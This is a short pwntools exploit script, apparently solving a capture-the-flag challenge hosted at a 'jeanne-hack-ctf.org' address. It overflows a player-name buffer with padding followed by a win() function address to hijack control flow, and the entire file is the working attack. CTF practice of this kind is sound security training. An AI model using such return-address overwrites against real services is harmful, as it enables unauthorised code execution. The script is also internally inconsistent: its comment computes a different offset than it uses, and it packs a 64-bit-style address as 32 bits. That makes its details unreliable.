from pwn import *

# Target remote host and port
host = 'pwn.jeanne-hack-ctf.org'
port = 9001

# Create remote connection
p = remote(host, port)
# Or start a local process
# p = process("./retro_level")

# Offset to return address (buffer size 16 + saved ebp ret addr assumed 4)
offset = 24 

# Address of win() function to hijack control flow
# This must be set to the correct address from the binary, for example using objdump, readelf or nm
win_addr = 0x401216

# Receive until the prompt
p.recvuntil(b"Enter your player name: ")

# Craft payload: 'A' * offset + packed address of win()
payload = b"A" * offset + p32(win_addr)

# Send payload
p.sendline(payload)

# Interact to see the output including the win message
p.interactive()

